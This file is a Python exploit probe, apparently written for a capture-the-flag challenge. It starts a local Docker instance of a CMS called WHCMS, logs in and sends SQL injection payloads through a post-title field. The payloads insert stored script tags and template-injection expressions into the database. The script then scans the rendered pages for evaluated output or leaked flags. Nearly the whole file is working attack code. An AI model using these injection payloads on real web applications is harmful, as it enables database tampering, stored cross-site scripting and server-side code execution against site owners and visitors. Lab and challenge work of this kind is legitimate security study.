#!/usr/bin/env python3
from __future__ import annotations

import contextlib
import hashlib
import html
import http.cookiejar
import json
import os
import shutil
import signal
import socket
import sqlite3
import subprocess
import time
import urllib.error
import urllib.parse
import urllib.request
from pathlib import Path


ATTEMPT = Path(__file__).resolve().parent
CHAL = ATTEMPT.parents[1]
OUT = ATTEMPT / "sqli_expression_stored_payload_probe"
RUNTIME = OUT / "runtime"
SRC_RUNTIME = CHAL / "solve" / "attempt-codex-03" / "docker_runtime_samples" / "run-0"
IMAGE = os.environ.get("WHCMS_IMAGE", "whcms-codex03-init:latest")
DOCKER_HOST = os.environ.get("DOCKER_HOST") or f"unix://{Path.home()}/.colima/default/docker.sock"


class NoRedirect(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, req, fp, code, msg, headers, newurl):  # type: ignore[override]
        return None


def docker_env() -> dict[str, str]:
    env = os.environ.copy()
    env["DOCKER_HOST"] = DOCKER_HOST
    return env


def free_port() -> int:
    with contextlib.closing(socket.socket(socket.AF_INET, socket.SOCK_STREAM)) as sock:
        sock.bind(("127.0.0.1", 0))
        return int(sock.getsockname()[1])


def sha256_hex(value: str) -> str:
    return hashlib.sha256(value.encode()).hexdigest()


def reset_runtime() -> None:
    if OUT.exists():
        shutil.rmtree(OUT)
    for sub in ["data", "config", "logs", "uploads", "run", "pkg-cache"]:
        (RUNTIME / sub).mkdir(parents=True, exist_ok=True)
    for rel in [
        "data/whcms.sqlite",
        "data/admin-note.txt",
        "config/uov_meta.json",
        "config/uov_public.bin",
        "logs/uov-selftest.log",
        "run/uov_private.json",
        "run/signer_secret",
    ]:
        dst = RUNTIME / rel
        dst.parent.mkdir(parents=True, exist_ok=True)
        shutil.copy2(SRC_RUNTIME / rel, dst)
    db = sqlite3.connect(RUNTIME / "data" / "whcms.sqlite")
    try:
        db.execute("update users set password_hash=? where username='reader'", (sha256_hex("readerpw"),))
        db.execute("update users set password_hash=? where username='whale'", (sha256_hex("whalepw"),))
        db.commit()
    finally:
        db.close()


def start_web(port: int) -> tuple[str, subprocess.Popen[bytes]]:
    OUT.mkdir(parents=True, exist_ok=True)
    name = f"whcms-codex10-expr-{os.getpid()}"
    sh = """
set -euo pipefail
chown -R whcms:whcms /app/data /app/config /app/logs /app/uploads /run/whcms /tmp/pkg-cache
gosu whcms /app/bin/whcms-web
"""
    cmd = [
        "docker",
        "run",
        "--rm",
        "--name",
        name,
        "--platform",
        "linux/amd64",
        "-p",
        f"127.0.0.1:{port}:3000",
        "-e",
        "PKG_NATIVE_CACHE_PATH=/tmp/pkg-cache",
        "-v",
        f"{RUNTIME / 'data'}:/app/data",
        "-v",
        f"{RUNTIME / 'config'}:/app/config",
        "-v",
        f"{RUNTIME / 'logs'}:/app/logs",
        "-v",
        f"{RUNTIME / 'uploads'}:/app/uploads",
        "-v",
        f"{RUNTIME / 'run'}:/run/whcms",
        "-v",
        f"{RUNTIME / 'pkg-cache'}:/tmp/pkg-cache",
        "--entrypoint",
        "/bin/bash",
        IMAGE,
        "-lc",
        sh,
    ]
    proc = subprocess.Popen(cmd, stdout=(OUT / "docker.stdout").open("wb"), stderr=(OUT / "docker.stderr").open("wb"), env=docker_env())
    return name, proc


def fetch(opener: urllib.request.OpenerDirector, base: str, path: str, *, data: dict[str, str] | None = None) -> dict:
    body = None
    headers = {}
    method = "GET"
    if data is not None:
        body = urllib.parse.urlencode(data, doseq=True).encode()
        headers["Content-Type"] = "application/x-www-form-urlencoded"
        method = "POST"
    try:
        resp = opener.open(urllib.request.Request(base + path, data=body, headers=headers, method=method), timeout=6)
    except urllib.error.HTTPError as err:
        resp = err
    text = resp.read().decode("utf-8", "replace")
    return {
        "status": getattr(resp, "code", None),
        "location": resp.headers.get("Location"),
        "content_type": resp.headers.get("Content-Type"),
        "body": text,
    }


def wait_ready(proc: subprocess.Popen[bytes], port: int) -> None:
    base = f"http://127.0.0.1:{port}"
    opener = urllib.request.build_opener(NoRedirect)
    deadline = time.time() + 30
    last = None
    while time.time() < deadline:
        if proc.poll() is not None:
            raise RuntimeError(f"web exited early rc={proc.returncode}")
        try:
            if fetch(opener, base, "/")["status"] == 200:
                return
        except Exception as exc:
            last = repr(exc)
        time.sleep(0.25)
    raise RuntimeError(f"web not ready: {last}")


def login(base: str) -> tuple[urllib.request.OpenerDirector, dict]:
    jar = http.cookiejar.CookieJar()
    opener = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(jar), NoRedirect)
    resp = fetch(opener, base, f"/login?{urllib.parse.urlencode({'username': 'reader', 'password': 'readerpw'})}")
    return opener, {k: resp[k] for k in resp if k != "body"}


def rows_for(tag: str) -> list[dict]:
    db = sqlite3.connect(RUNTIME / "data" / "whcms.sqlite")
    try:
        cols = ["id", "title", "body", "public", "author", "created_at"]
        return [
            dict(zip(cols, row))
            for row in db.execute(
                "select id,title,body,public,author,created_at from posts where title like ? or body like ? order by id",
                (f"%{tag}%", f"%{tag}%"),
            )
        ]
    finally:
        db.close()


def classify(text: str, tag: str, expected_raw: str) -> dict:
    pos = text.find(tag)
    if pos < 0:
        pos = text.find(expected_raw[:8])
    snippet = text[max(0, pos - 220) : pos + 520] if pos >= 0 else ""
    return {
        "has_tag": tag in text,
        "raw_expected": expected_raw in text,
        "escaped_expected": html.escape(expected_raw) in text,
        "evaluated_49": f"{tag}49" in text or f"{tag}_49" in text,
        "raw_script_tag": "<script>" in text and tag in text,
        "escaped_script_tag": "&lt;script&gt;" in text and tag in text,
        "flag_like": "NHNC{" in text,
        "server_error": "Server error" in text,
        "snippet": snippet,
    }


def main() -> int:
    short = os.environ.get("WHCMS_EXPR_TAG") or f"e{int(time.time()) % 100000}"
    reset_runtime()
    port = free_port()
    name, proc = start_web(port)
    base = f"http://127.0.0.1:{port}"
    report: dict = {"tag": short, "cases": [], "pages": {}}
    try:
        wait_ready(proc, port)
        opener, login_resp = login(base)
        report["login"] = login_resp
        cases = [
            {
                "label": "body_raw_ejs_char_expr",
                "expected": f"<%=7*7%>{short}",
                "payload": f"x',char(60)||'%=7*7%'||char(62)||'{short}',1,'whale','d')--",
            },
            {
                "label": "body_raw_script_char_expr",
                "expected": f"<script>{short}</script>",
                "payload": f"x',char(60)||'script'||char(62)||'{short}'||char(60)||'/script'||char(62),1,'whale','d')--",
            },
            {
                "label": "short_multirow_title_expr",
                "expected": f"<%=7*7%>{short}T",
                "payload": f"x','b',1,'r','d'),(char(60)||'%=7*7%'||char(62)||'{short}T','b',1,'whale','e')--",
            },
            {
                "label": "body_template_mixture_expr",
                "expected": f"{{{{7*7}}}}${{7*7}}<%=7*7%>{short}M",
                "payload": f"x','{{{{7*7}}}}${{7*7}}'||char(60)||'%=7*7%'||char(62)||'{short}M',1,'whale','d')--",
            },
        ]
        for case in cases:
            before = rows_for(short)
            resp = fetch(opener, base, "/dashboard/posts", data={"title": case["payload"], "text": "unused", "body": "unused"})
            after = rows_for(short)
            new_rows = [row for row in after if row not in before]
            report["cases"].append(
                {
                    "label": case["label"],
                    "payload": case["payload"],
                    "payload_len": len(case["payload"]),
                    "expected": case["expected"],
                    "response": {k: resp[k] for k in resp if k != "body"},
                    "body_head": resp["body"][:300],
                    "new_rows": new_rows,
                }
            )
        anon = urllib.request.build_opener(NoRedirect)
        rows = rows_for(short)
        report["rows"] = rows
        index = fetch(anon, base, "/")
        report["pages"]["index"] = classify(index["body"], short, "")
        for row in rows:
            page = fetch(anon, base, f"/post/{row['id']}")
            expected = ""
            for case in report["cases"]:
                for new_row in case["new_rows"]:
                    if new_row["id"] == row["id"]:
                        expected = case["expected"]
            report["pages"][f"post_{row['id']}"] = classify(page["body"], short, expected)
    finally:
        subprocess.run(["docker", "rm", "-f", name], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL, env=docker_env())
        if proc.poll() is None:
            proc.send_signal(signal.SIGTERM)
            try:
                proc.wait(timeout=3)
            except subprocess.TimeoutExpired:
                proc.send_signal(signal.SIGKILL)
                proc.wait(timeout=3)

    log_text = ""
    for log_name in ["docker.stdout", "docker.stderr"]:
        p = OUT / log_name
        if p.exists():
            log_text += p.read_text(errors="replace")
    report["log_tail"] = log_text[-5000:]
    summary = {
        "tag": short,
        "case_statuses": {c["label"]: c["response"]["status"] for c in report["cases"]},
        "case_new_row_counts": {c["label"]: len(c["new_rows"]) for c in report["cases"]},
        "rows": report["rows"],
        "raw_expected_pages": [label for label, page in report["pages"].items() if page["raw_expected"]],
        "escaped_expected_pages": [label for label, page in report["pages"].items() if page["escaped_expected"]],
        "evaluated_pages": [label for label, page in report["pages"].items() if page["evaluated_49"]],
        "script_raw_pages": [label for label, page in report["pages"].items() if page["raw_script_tag"]],
        "script_escaped_pages": [label for label, page in report["pages"].items() if page["escaped_script_tag"]],
        "flag_like_pages": [label for label, page in report["pages"].items() if page["flag_like"]],
        "log_has_sqlite_error": "SQLITE" in log_text.upper(),
    }
    (OUT / "report.json").write_text(json.dumps(report, indent=2) + "\n")
    (OUT / "summary.json").write_text(json.dumps(summary, indent=2) + "\n")
    print(json.dumps(summary, indent=2))
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
